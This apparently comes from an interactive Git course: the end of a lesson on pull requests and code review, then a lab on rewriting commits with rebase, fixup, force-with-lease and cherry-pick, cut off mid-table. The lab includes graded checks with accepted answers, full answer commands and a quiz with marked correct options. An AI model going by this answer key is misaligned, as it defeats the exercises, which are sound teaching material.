<p>Keep it small. One topic, a few dozen lines. Reviewers find most mistakes in small changes. After several hundred lines, they get tired and write &quot;looks good to me&quot;.</p>
<h2 id="s-when-a-check-fails">When a check fails</h2>
<p>The pull request shows a red cross. Click <strong>Details</strong> or the tab <strong>Checks</strong>. You see the steps of the job, and the failed one is open. Read from the first line that says error or FAIL, not from the last.</p>
<p>Then repair it <strong>on the same branch</strong>, commit and push. The pull request follows the branch, and the checks start again. Do not open a second one.</p>
<h2 id="s-the-review">The review</h2>
<p>A reviewer looks at the tab <strong>Files changed</strong> and can click a line number to comment on that line. At the end they choose one of three:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Result</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td>Comment</td>
<td>questions and ideas, no decision</td>
</tr>
<tr>
<td>Approve</td>
<td>it may be merged</td>
</tr>
<tr>
<td>Request changes</td>
<td>it must not be merged before this is repaired</td>
</tr>
</tbody></table></div>
<p>A comment can contain a <strong>suggestion</strong>: the finished new line. The author takes it with one click, <em>Commit suggestion</em>. Afterwards your copy at home is one commit behind: <code>git pull</code>.</p>
<p>When you have answered everything, ask for another look with the round arrow next to the reviewer: <strong>re-request review</strong>.</p>
<h3 id="s-what-to-look-for">What to look for</h3>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td>Does it do what the title says? And nothing else?</td>
<td>a &quot;typo fix&quot; that also changes a workflow</td>
</tr>
<tr>
<td>Who can do what after this?</td>
<td><code>chmod 777</code>, a new administrator, an open port</td>
</tr>
<tr>
<td>Does it contain a secret?</td>
<td>passwords, tokens, private keys</td>
</tr>
<tr>
<td>What happens with strange input?</td>
<td>empty files, spaces, quotes</td>
</tr>
<tr>
<td>New dependencies?</td>
<td>is the name spelled correctly, who makes it?</td>
</tr>
<tr>
<td>Is there a test?</td>
<td>the bug that was repaired should not come back</td>
</tr>
</tbody></table></div>
<p>Write about the code, not about the person. Say what should change <strong>and why</strong>. A question is often better than an order.</p>
<h3 id="s-try-it-yourself">Try it yourself</h3>
<p>You can get any pull request onto your computer. The server keeps its newest commit under a special name:</p>
<pre><code class="language-bash">git fetch origin pull/5/head:pr-5
git switch pr-5
</code></pre>
<p><code>main...pr-5</code> with three dots shows what the pull request changes: <code>git diff main...pr-5</code>.</p>
<h2 id="s-three-ways-to-merge">Three ways to merge</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Button</th>
<th>Result on main</th>
<th>Good for</th>
</tr>
</thead>
<tbody><tr>
<td>Create a merge commit</td>
<td>all commits, joined by a merge commit</td>
<td>keeping the complete story</td>
</tr>
<tr>
<td>Squash and merge</td>
<td><strong>one</strong> new commit</td>
<td>small changes with commits like &quot;typo&quot;</td>
</tr>
<tr>
<td>Rebase and merge</td>
<td>all commits, in one line, with new hashes</td>
<td>carefully prepared commits</td>
</tr>
</tbody></table></div>
<p>After a squash, Git at home does not recognise that your branch was merged, because the commit on <code>main</code> is a different one. <code>git branch -d</code> therefore refuses, and you use <code>-D</code>. That is one of the few good reasons for it.</p>
<pre><code class="language-bash">git switch main
git pull
git branch -D fix/berth-4
</code></pre>
<h2 id="s-forks">Forks</h2>
<p>You cannot push to projects of strangers. A <strong>fork</strong> is your own copy on the site. You change the copy, and then open a pull request from there to the original, which is called <strong>upstream</strong>.</p>
<pre><code class="language-bash">git clone git@boatyard.example:learner/harbour-clock.git
git remote add upstream https://boatyard.example/tidelines/harbour-clock.git
git fetch upstream
</code></pre>
<p>Read the file <code>CONTRIBUTING.md</code> first. It says what the project wants. For small changes you do not need a terminal: the site has an <strong>Edit</strong> button, which makes a branch for you.</p>
<p>For the owners, a pull request from a fork is code from a stranger. Checks for it run without the secrets of the project. Lab 12 shows why.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>Paige answers within a second or two, day and night. Real colleagues need longer. The site has a command line tool on GitHub and GitLab as well (<code>gh</code> and <code>glab</code>), which you will not find here.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.github.com/en/pull-requests/collaborating-with-pull-requests/proposing-changes-to-your-work-with-pull-requests/about-pull-requests" target="_blank" rel="noopener noreferrer">About pull requests, GitHub Docs</a></li>
<li><a href="https://google.github.io/eng-practices/review/" target="_blank" rel="noopener noreferrer">Google&#39;s guide to code review</a></li>
<li><a href="https://docs.gitlab.com/user/project/merge_requests/" target="_blank" rel="noopener noreferrer">Merge requests, GitLab Docs</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"08-rewriting",title:"Rewriting your commits",summary:"Turn a messy branch into a clear story before others read it, copy single commits, and force-push without hurting anybody.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["git","rebase","squash","cherry-pick","force-with-lease"],objectives:["Rebase a branch and solve a conflict on the way","Squash and reorder and reword and drop commits","Copy a repair to another branch","Know when rewriting is forbidden","Force-push safely"],standards:{nist:["SP 800-218"],cwe:["CWE-540"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","gitgraph","boatyard","editor","files","guide"],open:["gitgraph","terminal"],banner:!1,notify:{title:"From: Paige Riley",body:"I would love to review your branch weather, but it has commits called wip, oops and typo. Can you make a clean story of it first? Three commits would be perfect.",icon:"boatyard"},git:{ssh:!0,hub:{at:"/harbourline/berth-board",repos:[{name:"harbourline/berth-board",desc:"Which ship lies at which berth of Harbourline",steps:[{c:"Add the berth list",by:"mary",days:60,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Sandpiper,2026-10-19
3,free,
`,"README.md":`# Berth board

Which ship lies at which berth of Harbourline.
`,"board.conf":`title="Berth board"
refresh=30
`}},{t:"v1.0",msg:"In use at the harbour office",by:"mary"},{b:"release/1.0",by:"mary"},{sw:"main"},{b:"weather",by:"learner"},{c:"Add a script for the weather",by:"learner",days:6,f:{"weather.sh":`#!/usr/bin/env bash
# Prints the weather below the board
echo "wind: $(cat wind.txt)"
`,"wind.txt":`4 SW
`}},{c:"wip",by:"learner",days:5.9,a:{"weather.sh":`echo "waves: $(cat waves.txt)"
`},f:{"waves.txt":`0.5 m
`}},{c:"oops, forgot the unit",by:"learner",days:5.8,f:{"wind.txt":`4 Bft SW
`}},{c:"Show the weather in the settings",by:"learner",days:5.7,r:{"board.conf":["refresh=30",`refresh=30
weather=on`]}},{c:"debug output, remove later",by:"learner",days:5.6,f:{"debug.txt":`x=1
y=2
`}},{c:"Descirbe the weather in the readme",by:"learner",days:5.5,a:{"README.md":`
The weather comes from the station on the pier.
`}},{sw:"main",by:"mary"},{c:"Move Kestrel to berth 3",by:"mary",days:3,r:{"berths.csv":["3,free,","3,Kestrel,2026-11-13"]}},{c:`Escape ship names in the output

A ship with a semicolon in its name could run commands.`,by:"paige",days:2,f:{"escape.sh":`# makes a name safe for the shell
safe() { printf '%q' "$1"; }
`}},{c:"Refresh every 20 seconds",by:"lily",days:1.5,r:{"board.conf":["refresh=30","refresh=20"]}}]}]},repos:[{path:"/home/learner/berth-board",clone:"hub:harbourline/berth-board",url:"git@boatyard.example:harbourline/berth-board.git",steps:[{b:"weather",at:"origin/weather",by:"learner"}],config:{"branch.weather.remote":"origin","branch.weather.merge":"refs/heads/weather"}}]}},checks:[{id:"count",title:"How many commits does the branch `weather` have that `main` does not?",type:"answer_submitted",prompt:"Number",accept:["6","six"],see:{t:"Rebase: a new base",id:"s-rebase-a-new-base"},near:[{k:"cmd",re:"weather\\.\\.main",fl:"",html:"That is the other direction. You want <code>main..weather</code>."}],hints:["Two dots between the names: what is in the second, but not in the first?","<code>git log --oneline main..weather</code>, and count.","There are <strong>6</strong> commits."],learnHtml:"Six commits for one small function. Three of them say nothing useful. Look at the list first, so that you know what you want to keep.",answer:{v:"6"},titleHtml:"How many commits does the branch <code>weather</code> have that <code>main</code> does not?"},{id:"safe",title:"Before you rewrite anything: mark the state of `weather` with a second branch, `weather-backup`",type:"simulated_state",condition:"branch(/home/learner/berth-board, weather-backup) && anymsgLike(/home/learner/berth-board, weather-backup, /^wip\\n/)",see:{t:"The golden rule",id:"s-the-golden-rule"},near:[{k:"if",cond:"onbranch(/home/learner/berth-board, weather-backup)",html:"The backup is there, but now you stand on it. Go back: <code>git switch weather</code>."}],hints:["Make a branch, but do not switch to it.","<code>git branch weather-backup</code>"],learnHtml:"A branch is only a name, so a backup takes no time. If the rebase goes wrong, you put <code>weather</code> back to this name and nothing has happened.",answer:{cmds:["git branch weather-backup"]},titleHtml:"Before you rewrite anything: mark the state of <code>weather</code> with a second branch, <code>weather-backup</code>"},{id:"base",title:"Put the branch on top of the newest `main`, with a rebase. It stops with a conflict in `board.conf`: keep the 20 seconds and the weather",type:"simulated_state",condition:"contains(/home/learner/berth-board, weather, main) && linear(/home/learner/berth-board, weather) && notbusy(/home/learner/berth-board) && fileLike(/home/learner/berth-board, weather, board.conf, /refresh=20\\nweather=on/) && !fileLike(/home/learner/berth-board, weather, board.conf, /<<<<|====|>>>>/)",see:{t:"Rebase: a new base",id:"s-rebase-a-new-base"},near:[{k:"if",cond:"onbranch(/home/learner/berth-board, main)",html:"You are on <code>main</code>. That branch must not change. <code>git switch weather</code>, then <code>git rebase main</code>."},{k:"if",cond:"!notbusy(/home/learner/berth-board) && has(/home/learner/berth-board/board.conf, /<<<<|====|>>>>/)",html:"There are still markers in <code>board.conf</code>. The file needs three lines: the title, <code>refresh=20</code> and <code>weather=on</code>."},{k:"if",cond:"!notbusy(/home/learner/berth-board)",html:"The rebase is waiting for you. <code>git add board.conf</code>, then <code>git rebase --continue</code>."},{k:"cmd",re:"^git merge main",fl:"",html:"That joins the lines with a merge commit. Undo it with <code>git reset --hard weather-backup</code>, and use <code>git rebase main</code>."},{k:"if",cond:"contains(/home/learner/berth-board, weather, main) && linear(/home/learner/berth-board, weather)",html:"The base is right, but <code>board.conf</code> is not. It needs <code>refresh=20</code> and <code>weather=on</code>. Correct it and commit, or start again from the backup."}],hints:["<code>git rebase main</code>. When it stops, open <code>board.conf</code>.","The result needs both: <code>refresh=20</code> from <code>main</code>, and below it <code>weather=on</code> from you. Remove all markers.","Then <code>git add board.conf</code> and <code>git rebase --continue</code>. In the editor, accept the message."],learnHtml:"Git goes to the newest <code>main</code> and applies your six commits there, one after the other. One of them does not fit, because Lily changed the line next to yours. HEAD is <code>main</code> this time, and your own commit is the incoming one.",answer:{cmds:["git switch weather","git rebase main",`printf 'title="Berth board"\\nrefresh=20\\nweather=on\\n' > board.conf`,"git add board.conf","GIT_EDITOR=true git rebase --continue"]},titleHtml:"Put the branch on top of the newest <code>main</code>, with a rebase. It stops with a conflict in <code>board.conf</code>: keep the 20 seconds and the weather"},{id:"hash",title:"The first commit of the branch is still called Add a script for the weather. Does it have the same hash as before the rebase?",type:"answer_submitted",prompt:"yes or no",accept:["no","/^no\\b/"],see:{t:"The golden rule",id:"s-the-golden-rule"},near:[{k:"ans",v:"yes",html:"Look at the seven characters in front of both. They are different."}],hints:["Compare the lists of the two branches.","<code>git log --oneline main..weather</code> and <code>git log --oneline -6 weather-backup</code>.","The hashes are different, so the answer is <strong>no</strong>."],learnHtml:"The change is the same, the author is the same, even the date. But the parent is another one, and the parent is part of the hash. So it is a different commit, and the old one still exists in your backup branch.",answer:{v:"no"},titleHtml:"The first commit of the branch is still called Add a script for the weather. Does it have the same hash as before the rebase?"},{id:"drop",title:"Start an interactive rebase onto `main`, and drop the commit with the debug output",type:"simulated_state",condition:"contains(/home/learner/berth-board, weather, main) && nointree(/home/learner/berth-board, weather, debug.txt) && !anymsgLike(/home/learner/berth-board, weather, /^debug output/) && notbusy(/home/learner/berth-board)",see:{t:"Interactive rebase: edit the list",id:"s-interactive-rebase-edit-the-list"},near:[{k:"if",cond:"exists(/home/learner/berth-board/debug.txt) && !anymsgLike(/home/learner/berth-board, weather, /^debug output/)",html:"The commit was melted into another one, so the file is still there. Go back with <code>git reset --hard ORIG_HEAD</code>, and use <code>drop</code>."},{k:"cmd",re:"^git rm debug.txt",fl:"",html:"That makes one more commit, and the file stays in the history. Undo it with <code>git restore --staged --worktree debug.txt</code>, and use <code>git rebase -i main</code>."},{k:"if",cond:"!notbusy(/home/learner/berth-board)",html:"The rebase has stopped. <code>git status</code> says what it wants. <code>git rebase --abort</code> takes you back."}],hints:["<code>git rebase -i main</code> opens the list. The oldest commit is on top.","In the line debug output, replace <code>pick</code> with <code>drop</code>, or delete the line. Save and close.","In nano: change the word, Ctrl+O, Enter, Ctrl+X. Without an editor: <code>GIT_SEQUENCE_EDITOR=&quot;sed -i &#39;/debug output/d&#39;&quot; git rebase -i main</code>."],learnHtml:"Debug files do not belong in the history. Now nobody else has seen the commit, so you can make it disappear completely. A revert would only add noise.",answer:{cmds:[`GIT_SEQUENCE_EDITOR="sed -i '/debug output/d'" git rebase -i main`]},titleHtml:"Start an interactive rebase onto <code>main</code>, and drop the commit with the debug output"},{id:"squash",title:"Melt wip and oops into the commit Add a script for the weather, so that their messages disappear",type:"simulated_state",condition:"contains(/home/learner/berth-board, weather, main) && intree(/home/learner/berth-board, weather, waves.txt) && fileLike(/home/learner/berth-board, weather, wind.txt, /Bft/) && !anymsgLike(/home/learner/berth-board, weather, /(^|\\n)(wip|oops)/) && notbusy(/home/learner/berth-board)",see:{t:"Interactive rebase: edit the list",id:"s-interactive-rebase-edit-the-list"},near:[{k:"if",cond:"anymsgLike(/home/learner/berth-board, weather, /\\n(wip|oops)/)",html:"You used <code>squash</code>, so the old messages are still in the text. Clean it: <code>git rebase -i main</code> with <code>reword</code> in front of the first commit."},{k:"if",cond:"nointree(/home/learner/berth-board, weather, waves.txt)",html:"The change of wip is gone, that was <code>drop</code>. Go back with <code>git reset --hard ORIG_HEAD</code>, and use <code>fixup</code>."}],hints:["<code>git rebase -i main</code> again. Change the words in front of wip and oops.","Put <code>fixup</code> (or <code>f</code>) in front of both. They melt into the line above.","Without an editor: <code>GIT_SEQUENCE_EDITOR=&quot;sed -i -e &#39;s/^pick \\(.* wip\\)/fixup \\1/&#39; -e &#39;s/^pick \\(.* oops\\)/fixup \\1/&#39;&quot; git rebase -i main</code>."],learnHtml:"Three commits, one topic. After this, a reviewer sees one finished step. <code>fixup</code> keeps the change and forgets the message, and that is right for wip and oops.",answer:{cmds:[`GIT_SEQUENCE_EDITOR="sed -i -e 's/^pick \\(.* wip\\)/fixup \\1/' -e 's/^pick \\(.* oops\\)/fixup \\1/'" git rebase -i main`]},titleHtml:"Melt wip and oops into the commit Add a script for the weather, so that their messages disappear"},{id:"word",title:"Correct the typo in the message Descirbe the weather in the readme",type:"simulated_state",condition:"contains(/home/learner/berth-board, weather, main) && msgLike(/home/learner/berth-board, weather, /^Describe the weather/) && !anymsgLike(/home/learner/berth-board, weather, /Descirbe/) && notbusy(/home/learner/berth-board)",see:{t:"Interactive rebase: edit the list",id:"s-interactive-rebase-edit-the-list"},near:[{k:"if",cond:"msgLike(/home/learner/berth-board, weather~1, /Descirbe/)",html:"You made a new commit on top. Take it away with <code>git reset --hard HEAD~1</code>, and use <code>--amend</code>."}],hints:["The newest commit can be corrected with <code>git commit</code> and one option.","<code>git commit --amend -m &quot;Describe the weather in the readme&quot;</code>"],learnHtml:"The typo is in the message of the newest commit. For the newest one, you know a shorter way from lab 3. For an older one, you would write <code>reword</code> in the list.",answer:{cmds:['git commit --amend -m "Describe the weather in the readme"']},titleHtml:"Correct the typo in the message Descirbe the weather in the readme"},{id:"fix",title:"You find one more mistake: `wind.txt` must say `5 Bft SW`. Make it a fixup commit for the first commit of the branch, and let autosquash put it there",type:"simulated_state",condition:"contains(/home/learner/berth-board, weather, main) && fileLike(/home/learner/berth-board, weather, wind.txt, /^5 Bft SW/) && ahead(/home/learner/berth-board, main, weather, 3) && !anymsgLike(/home/learner/berth-board, weather, /^fixup!/) && notbusy(/home/learner/berth-board)",see:{t:"Fixup commits",id:"s-fixup-commits"},near:[{k:"if",cond:"anymsgLike(/home/learner/berth-board, weather, /^fixup!/)",html:"The fixup commit is there. Now <code>git rebase -i --autosquash main</code>, and save the list as it is."},{k:"if",cond:"changed(/home/learner/berth-board, wind.txt)",html:"Changed. Now <code>git add wind.txt</code> and <code>git commit --fixup</code> with the hash of the first commit of the branch."},{k:"if",cond:"fileLike(/home/learner/berth-board, weather, wind.txt, /^5 Bft/) && !ahead(/home/learner/berth-board, main, weather, 3)",html:"The branch should have exactly three commits now. Look at <code>git log --oneline main..</code>, and melt what is too much."}],hints:["<code>echo &quot;5 Bft SW&quot; &gt; wind.txt</code>, then <code>git add wind.txt</code>. Find the first commit of the branch in <code>git log --oneline main..</code>.","<code>git commit --fixup</code> and its hash. After that, <code>git rebase -i --autosquash main</code>, and save the list without a change.","In place of the hash you can write <code>&#39;:/^Add a script for the weather&#39;</code>. Without an editor: <code>GIT_SEQUENCE_EDITOR=true git rebase -i --autosquash main</code>."],learnHtml:"You will often find a mistake that belongs into an older commit. A fixup commit says to which one, and autosquash does the sorting. So the story stays clean, and you do not have to search in the list.",answer:{cmds:['echo "5 Bft SW" > wind.txt',"git add wind.txt","git commit --fixup ':/^Add a script for the weather'","GIT_SEQUENCE_EDITOR=true git rebase -i --autosquash main"]},titleHtml:"You find one more mistake: <code>wind.txt</code> must say <code>5 Bft SW</code>. Make it a fixup commit for the first commit of the branch, and let autosquash put it there"},{id:"force",title:"The server still has the old commits. Push your new version, with the option that protects the work of others",type:"simulated_state",condition:"typed(/^git push\\b.*--force-with-lease/) && same(/home/learner/berth-board, weather, origin/weather) && ahead(hub:harbourline/berth-board, main, weather, 3)",see:{t:"Force-push, carefully",id:"s-force-push-carefully"},near:[{k:"if",cond:"git-push-forced && !typed(/--force-with-lease/)",html:"It worked, but <code>--force</code> never looks at what it destroys. Get used to <code>--force-with-lease</code>. Type it once now, it will say that everything is up to date."},{k:"if",cond:"git-push-rejected ~ /non-fast-forward/",html:"As expected. Read the lesson about force-push, then <code>git push --force-with-lease</code>."},{k:"cmd",re:"^git pull",fl:"",html:"That would bring all the old commits back. If it happened: <code>git reset --hard ORIG_HEAD</code>. Then <code>git push --force-with-lease</code>."}],hints:["First try <code>git push</code>, and read why it refuses.","<code>git push</code> with the option <code>--force-with-lease</code>.","<code>git push --force-with-lease</code>"],learnHtml:"A normal push is rejected, because the server has the six old commits. You know that nobody else uses this branch. With lease, Git checks that this is really so: it refuses if the server has something that you have not seen.",answer:{cmds:["git push --force-with-lease"]},titleHtml:"The server still has the old commits. Push your new version, with the option that protects the work of others"},{id:"pick",title:"The office still uses `release/1.0`. Copy only the commit Escape ship names in the output to that branch",type:"simulated_state",condition:"branch(/home/learner/berth-board, release/1.0) && intree(/home/learner/berth-board, release/1.0, escape.sh) && !fileLike(/home/learner/berth-board, release/1.0, berths.csv, /Kestrel/)",see:{t:"Cherry-pick: copy one commit",id:"s-cherry-pick-copy-one-commit"},near:[{k:"if",cond:"onbranch(/home/learner/berth-board, release/1.0) && fileLike(/home/learner/berth-board, release/1.0, berths.csv, /Kestrel/)",html:"You brought everything from <code>main</code>. Go back with <code>git reset --hard origin/release/1.0</code>, and pick only the one commit."},{k:"if",cond:"onbranch(/home/learner/berth-board, weather) && intree(/home/learner/berth-board, weather, escape.sh)",html:"<code>weather</code> has this commit already, from <code>main</code>. The copy belongs on <code>release/1.0</code>: <code>git switch release/1.0</code>."}],hints:["Switch to <code>release/1.0</code>. Git creates it from the branch on the server.","Find the hash in <code>git log --oneline main</code>, then <code>git cherry-pick -x</code> and the hash.","<code>git switch release/1.0</code>, then <code>git cherry-pick -x &#39;:/^Escape ship names&#39;</code>."],learnHtml:"The office runs version 1.0 and needs the security repair of Paige, but not the new berth list. Copying a repair to an older version is called a backport. Every serious project does this for its security fixes.",answer:{cmds:["git switch release/1.0","git cherry-pick -x ':/^Escape ship names'"]},titleHtml:"The office still uses <code>release/1.0</code>. Copy only the commit Escape ship names in the output to that branch"},{id:"rel",title:"Push `release/1.0`. A normal push is enough. Why does it work without force? Which word does Git use for a branch that only moved forward?",detail:"Two words with a dash.",type:"answer_submitted",prompt:"Two words",accept:["fast-forward","fast forward"],see:{t:"Force-push, carefully",id:"s-force-push-carefully"},near:[{k:"ans",v:"push",html:"That is the command. Git calls the movement by a word that you know from merging."}],hints:["<code>git push</code>, and look at the line with the arrow. There are two dots between the hashes, not three, and no plus sign.","It is the word that <code>git merge</code> prints when it only moves the name.","The word is <strong>fast-forward</strong>."],learnHtml:"You added one commit on top of what the server has. Nothing is replaced, so no force is needed. Git has a word for a branch that only moves forward. You saw it in lab 4, when a merge had nothing to join.",answer:{v:"fast-forward"},titleHtml:"Push <code>release/1.0</code>. A normal push is enough. Why does it work without force? Which word does Git use for a branch that only moved forward?",detailHtml:"Two words with a dash."},{id:"bye",title:"Everything is safe on the server. Delete `weather-backup`",type:"simulated_state",condition:"nobranch(/home/learner/berth-board, weather-backup) && ahead(/home/learner/berth-board, main, weather, 3) && intree(hub:harbourline/berth-board, release/1.0, escape.sh)",see:{t:"The golden rule",id:"s-the-golden-rule"},near:[{k:"if",cond:"nobranch(/home/learner/berth-board, weather-backup) && !intree(hub:harbourline/berth-board, release/1.0, escape.sh)",html:"The backup is gone. <code>release/1.0</code> is still only on your computer: <code>git switch release/1.0</code>, <code>git push</code>."},{k:"if",cond:"git-not-merged",html:"Correct, it was never merged. You are sure, so use <code>-D</code>."}],hints:["First make sure that <code>release/1.0</code> is pushed.","<code>git branch -d weather-backup</code> refuses. Read why.","<code>git push</code>, then <code>git branch -D weather-backup</code>."],learnHtml:"The new version is on the server, and the review can start. The old commits are not needed any more. Git will refuse the small <code>-d</code>, because these commits are in no other branch. This time that is exactly what you want to throw away.",answer:{cmds:["git switch release/1.0","git push","git branch -D weather-backup"]},titleHtml:"Everything is safe on the server. Delete <code>weather-backup</code>"}],flags:[],quiz:[{id:"q1",prompt:"What does a rebase do with your commits?",options:["It moves them to another branch, with the same hashes","It deletes them for ever","It joins them into one merge commit","It makes new commits on another base"],correct:3,explanation:"The parent is part of a commit, so every hash changes. The old commits stay in the reflog for a while.",promptHtml:"What does a rebase do with your commits?",optionsHtml:["It moves them to another branch, with the same hashes","It deletes them for ever","It joins them into one merge commit","It makes new commits on another base"],explHtml:"The parent is part of a commit, so every hash changes. The old commits stay in the reflog for a while."},{id:"q2",prompt:"On which branch must you never rewrite commits?",options:["`main`, which the whole team builds on","A backup branch","Your own, which nobody else uses","Your own, before the first push"],correct:0,explanation:"Everybody who has the old commits would get double commits and strange conflicts. The golden rule: do not rewrite what others already use.",promptHtml:"On which branch must you never rewrite commits?",optionsHtml:["<code>main</code>, which the whole team builds on","A backup branch","Your own, which nobody else uses","Your own, before the first push"],explHtml:"Everybody who has the old commits would get double commits and strange conflicts. The golden rule: do not rewrite what others already use."},{id:"q3",prompt:"Why `--force-with-lease` and not `--force`?",options:["It refuses if the server has commits you have not seen","It is faster, because it sends only the commits that are new","It works without a network","It asks for your password first"],correct:0,explanation:"Somebody may have added a commit to your branch in the meantime. With `--force`, it would silently disappear.",promptHtml:"Why <code>--force-with-lease</code> and not <code>--force</code>?",optionsHtml:["It refuses if the server has commits you have not seen","It is faster, because it sends only the commits that are new","It works without a network","It asks for your password first"],explHtml:"Somebody may have added a commit to your branch in the meantime. With <code>--force</code>, it would silently disappear."},{id:"q4",prompt:"In an interactive rebase, what is the difference between squash and fixup?",options:["squash keeps both messages, fixup only the first","There is none","fixup is only for bugs","squash needs a merge commit, fixup works on a straight line"],correct:0,explanation:"Both melt the change into the commit above. For wip and typo, fixup is what you want.",promptHtml:"In an interactive rebase, what is the difference between squash and fixup?",optionsHtml:["squash keeps both messages, fixup only the first","There is none","fixup is only for bugs","squash needs a merge commit, fixup works on a straight line"],explHtml:"Both melt the change into the commit above. For wip and typo, fixup is what you want."},{id:"q5",prompt:"You pushed a password an hour ago. You remove the commit with a rebase and force-push. What else must happen?",options:["Change the password, the old commit may be copied","Nothing, because nobody can find the old commit any more","Restart the server, so that it forgets the commit","Delete your own copy"],correct:0,explanation:"On hosting sites, old commits stay reachable by their hash for a long time. Bots find new secrets within minutes.",promptHtml:"You pushed a password an hour ago. You remove the commit with a rebase and force-push. What else must happen?",optionsHtml:["Change the password, the old commit may be copied","Nothing, because nobody can find the old commit any more","Restart the server, so that it forgets the commit","Delete your own copy"],explHtml:"On hosting sites, old commits stay reachable by their hash for a long time. Bots find new secrets within minutes."}],groups:[{title:"A new base",checks:["count","safe","base","hash"]},{title:"Edit the list",checks:["drop","squash","word","fix"]},{title:"Share it",checks:["force","pick","rel","bye"]}],walk:`<ol>
<li>Count the commits.</li>
<li>Make a backup branch.</li>
<li>Rebase onto <code>main</code>, solve the conflict.</li>
<li>Compare the hashes.</li>
<li>Drop the debug commit.</li>
<li>Melt wip and oops into the first commit.</li>
<li>Reword the last one.</li>
<li>Make a fixup commit and autosquash.</li>
<li>Force-push with lease.</li>
<li>Cherry-pick the security fix to <code>release/1.0</code>.</li>
<li>Push it normally.</li>
<li>Delete the backup.</li>
</ol>
`,lessonHtml:`<p>While you work, you commit often and carelessly: <em>wip</em>, <em>oops</em>, <em>typo</em>. That is fine. Before others read your branch, you make a clear story out of it. Git has a tool for this, and one golden rule.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Move a branch to a new base</li>
<li>Drop, melt, reorder and rename commits</li>
<li>Copy a single commit to another branch</li>
<li>When rewriting is forbidden</li>
<li>Force-push without destroying the work of others</li>
</ul>
<h2 id="s-the-golden-rule">The golden rule</h2>
<p><strong>Do not rewrite commits that other people already use.</strong></p>
<p>A commit&#39;s hash is calculated from its content, its message and its parent. Change anything, and it is a <strong>new</strong> commit. If others have built on the old one, both versions exist now, and somebody has to clean that up. So: your own branch, yes. <code>main</code>, never.</p>
<p>A safety net costs nothing. Before you start, put a second name on the old state:</p>
<pre><code class="language-bash">git branch weather-backup
</code></pre>
<p>If something goes wrong: <code>git reset --hard weather-backup</code>. Without a backup, <code>ORIG_HEAD</code> and the reflog help too.</p>
<h2 id="s-rebase-a-new-base">Rebase: a new base</h2>
<p>Your branch began a week ago. Since then, <code>main</code> has moved on.</p>
<pre><code>before:  A---B---C---D   main            after:  A---B---C---D   main
          \\                                                   \\
           X---Y---Z     weather                               X&#39;--Y&#39;--Z&#39;   weather
</code></pre>
<pre><code class="language-bash">git switch weather
git rebase main
</code></pre>
<p>Git goes to <code>D</code> and applies your changes there, one after the other. <code>X&#39;</code> has the same change as <code>X</code>, but a new hash. The result is one straight line, as if you had started today.</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th><code>git merge main</code></th>
<th><code>git rebase main</code></th>
</tr>
</thead>
<tbody><tr>
<td>Your commits</td>
<td>stay as they are</td>
<td>are made new</td>
</tr>
<tr>
<td>History</td>
<td>shows both lines and a merge commit</td>
<td>one line</td>
</tr>
<tr>
<td>On shared branches</td>
<td>fine</td>
<td>forbidden</td>
</tr>
</tbody></table></div>
<h3 id="s-a-conflict-during-a-rebase">A conflict during a rebase</h3>
<p>It stops at the commit that does not fit:</p>
<pre><code>CONFLICT (content): Merge conflict in board.conf
error: could not apply 1a2b3c4... Show the weather in the settings
</code></pre>
<ol>
<li>Edit the file, remove the markers.</li>
<li><code>git add board.conf</code></li>
<li><code>git rebase --continue</code></li>
</ol>
<p>Not <code>git commit</code>. If you want to stop: <code>git rebase --abort</code> brings back everything. One trap: <em>ours</em> and <em>theirs</em> are the other way round here. HEAD is the new base, and your own commit is the incoming one.</p>
<h2 id="s-interactive-rebase-edit-the-list">Interactive rebase: edit the list</h2>
<pre><code class="language-bash">git rebase -i main
</code></pre>
<p>An editor opens with a list. The <strong>oldest</strong> commit is on top:</p>
<pre><code>pick 1a2b3c4 Add a script for the weather
pick 2b3c4d5 wip
pick 3c4d5e6 oops, forgot the unit
pick 4d5e6f7 Show the weather in the settings
pick 5e6f7a8 debug output, remove later
pick 6f7a8b9 Descirbe the weather in the readme
</code></pre>
<p>You change the words in front, save and close:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Word</th>
<th>Short</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td><code>pick</code></td>
<td><code>p</code></td>
<td>take the commit as it is</td>
</tr>
<tr>
<td><code>reword</code></td>
<td><code>r</code></td>
<td>take it, but edit the message</td>
</tr>
<tr>
<td><code>edit</code></td>
<td><code>e</code></td>
<td>stop here, so that you can change the commit</td>
</tr>
<tr>
<td><code>squash</code></td>
<td><code>s</code></td>
<td>melt it into the one above, keep both messages</td>
</tr>
<tr>
<td><code>fixup</code></td>
<td><code>f</code></td>
<td>melt it into the one above, forget its message</td>
</tr>
<tr>
<td><code>drop</code></td>
<td><code>d</code></td>
<td>leave it out. Deleting the line does the same</td>
</tr>
</tbody></table></div>
<p>You can also move lines. If the rebase stops, <code>git status</code> says what to do next. You do not have to do everything at once: several small rebases are easier than one big one.</p>
<p>In nano, change the words, then Ctrl+O, Enter, Ctrl+X.</p>
<h2 id="s-fixup-commits">Fixup commits</h2>
<p>You find a mistake in an older commit of your branch. Repair it, and tell Git to which commit it belongs:</p>
<pre><code class="language-bash">git add wind.txt
git commit --fixup 1a2b3c4
git rebase -i --autosquash main
</code></pre>
<p>The first command makes a commit called <code>fixup! Add a script for the weather</code>. With <code>--autosquash</code>, Git sorts it to the right place in the list by itself. You only save.</p>
<h2 id="s-force-push-carefully">Force-push, carefully</h2>
<p>After a rebase, the server still has the old commits. A normal push is rejected, because your branch did not only move forward.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>What it does</th>
</tr>
</thead>
<tbody><tr>
<td><code>git push --force</code></td>
<td>overwrites the branch on the server. Always</td>
</tr>
<tr>
